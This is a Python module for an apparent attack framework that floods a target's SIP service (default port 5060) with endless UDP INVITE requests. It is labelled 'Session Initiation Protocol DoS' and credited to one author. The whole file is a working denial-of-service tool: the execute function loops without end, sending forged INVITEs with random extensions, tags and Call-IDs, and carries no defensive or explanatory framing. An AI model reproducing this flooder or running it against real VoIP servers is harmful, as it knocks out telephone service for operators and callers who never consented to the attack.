from lib.proto import socket
import random
import smf

metadata = {
    "Name": "Session Initiation Protocol DoS",
    "Description": """
Send thousands of SIP requests to the connection
phone delay to error.
""",
    "Author": ["zxelzy"],
    "Action": [
        ["DoS", {"Description": "Spam thousands of requests"}],
        ["SIP", {"Description": "Telephone traffic"}],
    ],
    "DefaultAction": "DoS",
    "License": "SMF Lisense",
    "Date": "2025-09-13",
}
REQUIRED_OPTIONS = {"IP": "", "PORT": "standar port 5060"}


def execute(options, log):
    ip = options.get("IP")
    port = options.get("PORT")

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    log.printi(f"Starting SIP Invite Flood on {ip}:{port}")
    count = 0
    try:
        while True:
            fake_ext = random.randint(100, 9999)
            payload = (
                f"INVITE sip:{fake_ext}@{ip} SIP/2.0\r\n"
                f"From: <sip:storm@{ip}>;tag={random.randint(100,999)}\r\n"
                f"To: <sip:{fake_ext}@{ip}>\r\n"
                f"Call-ID: {random.getrandbits(32)}\r\n"
                "CSeq: 1 INVITE\r\n"
                "Max-Forwards: 70\r\n\r\n"
            )
            n = sock.sendto(payload, (ip, port))
            count += n
            log.printf(f"Sent {count} packets...", end="\r")
    except Exception as e:
        log.printw(f"ERROR =>", e)
    finally:
        sock.close()
